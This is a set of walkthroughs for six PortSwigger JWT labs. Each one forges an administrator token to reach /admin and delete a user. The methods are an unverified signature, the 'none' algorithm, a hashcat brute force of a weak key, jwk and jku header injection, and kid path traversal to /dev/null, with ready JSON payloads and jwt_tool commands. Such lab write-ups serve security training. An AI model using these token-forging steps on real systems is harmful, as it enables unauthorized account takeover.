<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature):<br> JWT authentication bypass via unverified signature

</summary>

***This lab uses a JWT-based mechanism for handling sessions. Due to implementation flaws, the server doesn't verify the signature of any JWTs that it receives.<br>To solve the lab, modify your session token to gain access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (manual)

    1. Log in as `wiener:peter`.
    2. Visit `/admin`.
    3. Notice the cookie that has been generated is a JWT.
    4. Craft a JWT at [jwt.io](https://jwt.io), naming the `sub` as `administrator`.
        - from (default boilerplate)
            ```json
            {
              "alg": "HS256",
              "typ": "JWT"
            }
            {
              "sub": "1234567890",
              "name": "John Doe",
              "iat": 1516239022
            }
            ```
        - to
            ```json
            {
              "alg": "HS256",
              "typ": "JWT"
            }
            {
              "sub": "administrator",
              "name": "John Doe",
              "iat": 1516239022
            }
            ```
    5. Set the generated JWT as the cookie for the rest of the *requests*.
    6. Delete poor `carlos`.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification):<br>JWT authentication bypass via flawed signature verification

</summary>

***This lab uses a JWT-based mechanism for handling sessions. The server is insecurely configured to accept unsigned JWTs.<br>To solve the lab, modify your session token to gain access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (manual)

    1. Log in as `wiener:peter`.
    2. Notice the cookie has been set to a generated JWT.
    3. Go to [token.dev](https://token.dev/), to modify the JWT.
        - from
            ```json
            {
              "kid": "169ec1f2-8a4d-4b13-8681-93db8dfa58e2",
              "alg": "RS256"
            }
            {
              "iss": "portswigger",
              "exp": 1720676204,
              "sub": "wiener"
            }
            ```
        - to
            ```json
            {
              "kid": "169ec1f2-8a4d-4b13-8681-93db8dfa58e2",
              "alg": "noNe"
            }
            {
              "iss": "portswigger",
              "exp": 1720676204,
              "sub": "administrator"
            }
            ```
    4. No signing key here, but the trailing `.` is required still.
    5. Set the generated JWT as the cookie for the rest of the *requests*.
    6. Delete poor `carlos`.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key):<br>JWT authentication bypass via weak signing key

</summary>

***This lab uses a JWT-based mechanism for handling sessions. It uses an extremely weak secret key to both sign and verify tokens. This can be easily brute-forced using a [wordlist of common secrets](https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list).<br>To solve the lab, first brute-force the website's secret key. Once you've obtained this, use it to sign a modified session token that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (manual)

    1. Log in as `wiener:peter`, and visit the `/admin` endpoint.
    2. Copy the generated JWT from the cookie.
    3. Run command.
        ```sh
        hashcat -a 0 -m 16500 "<copied JWT>" https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list
        ```
    4. Modify JWT, in [jwt.io](https://jwt.io/).
        - from
            ```json
            {
              "kid": "9bba9fbb-0da4-435e-9f9d-5dbe1ee53f11",
              "alg": "HS256"
            }
            {
              "iss": "portswigger",
              "exp": 1720681710,
              "sub": "wiener"
            }
            SIGNATURE
            ```
        - to
            ```json
            {
              "kid": "9bba9fbb-0da4-435e-9f9d-5dbe1ee53f11",
              "alg": "HS256"
            }
            {
              "iss": "portswigger",
              "exp": 1720681710,
              "sub": "administrator"
            }
            secret1
            ```
    5. Use the modified JWT on the rest of the *requests*.
    6. Delete poor `carlos`.

> NOTE:<br>
> When using `hashcat`, paste the whole JWT no just the last third part of it.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jwk-header-injection):<br>JWT authentication bypass via jwk header injection

</summary>

***This lab uses a JWT-based mechanism for handling sessions. The server supports the `jwk` parameter in the JWT header. This is sometimes used to embed the correct verification key directly in the token. However, it fails to check whether the provided key came from a trusted source.<br>To solve the lab, modify and sign a JWT that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (automatic)

    1. Get ticarpi's [`jwt_tool`](https://github.com/ticarpi/jwt_tool).
    2. Log in as `wiener:peter`.
    3. Run command:
        ```sh
        python3 jwt_tool.py <JWT> -X i -T
        ```
    4. During tampering change:
        
        1. `"kid": "uuid"` -> `"kid": "jwt_tool"`.
        2. `"sub": "wiener"` -> `"sub": "administrator"`.

    5. Use crafted JWT to set the cookie.
    6. Delete poor `carlos`.


</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection):<br>JWT authentication bypass via jku header injection

</summary>

***This lab uses a JWT-based mechanism for handling sessions. The server supports the `jku` parameter in the JWT header. However, it fails to check whether the provided URL belongs to a trusted domain before fetching the key.<br>To solve the lab, forge a JWT that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (automatic)

    1. Log in as `wiener:peter`.
    2. Run [`jwt_tool`](https://github.com/ticarpi/jwt_tool):
        ```sh
        python3 jwt_tool.py <JWT> -X s -ju exploit-uuid.exploit-server.net -T
        ```
    3. Run and paste the result from clipboard to the exploit-server.
        ```sh
        cat ~/.jwt_tool/jwttool_custom_jwks.json | pbcopy
        ```
    4. Copy the crafted JWT and set it as the cookie for the rest of the *requests*.
    5. Go to `/admin`, and delete poor `carlos`.


</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal):<br>JWT authentication bypass via kid header path traversal

</summary>

***This lab uses a JWT-based mechanism for handling sessions. In order to verify the signature, the server uses the `kid` parameter in JWT header to fetch the relevant key from its filesystem.<br>To solve the lab, forge a JWT that gives you access to the admin panel at `/admin`, then delete the user `carlos`.<br>You can log in to your own account using the following credentials: `wiener:peter`***

- Solution (automatic)

    1. Log in as `wiener:peter`.
    2. Run:
        ```sh
        python3 jwt_tool.py <JWT> -I -hc kid -hv '../../../../../dev/null' -pc sub -pv administrator -S hs256 -p ''
        ```
    3. Set the JWT as the cookie for the rest of the *requests*.
    4. Go to `/admin` panel and delete poor `carlos`.

</details>
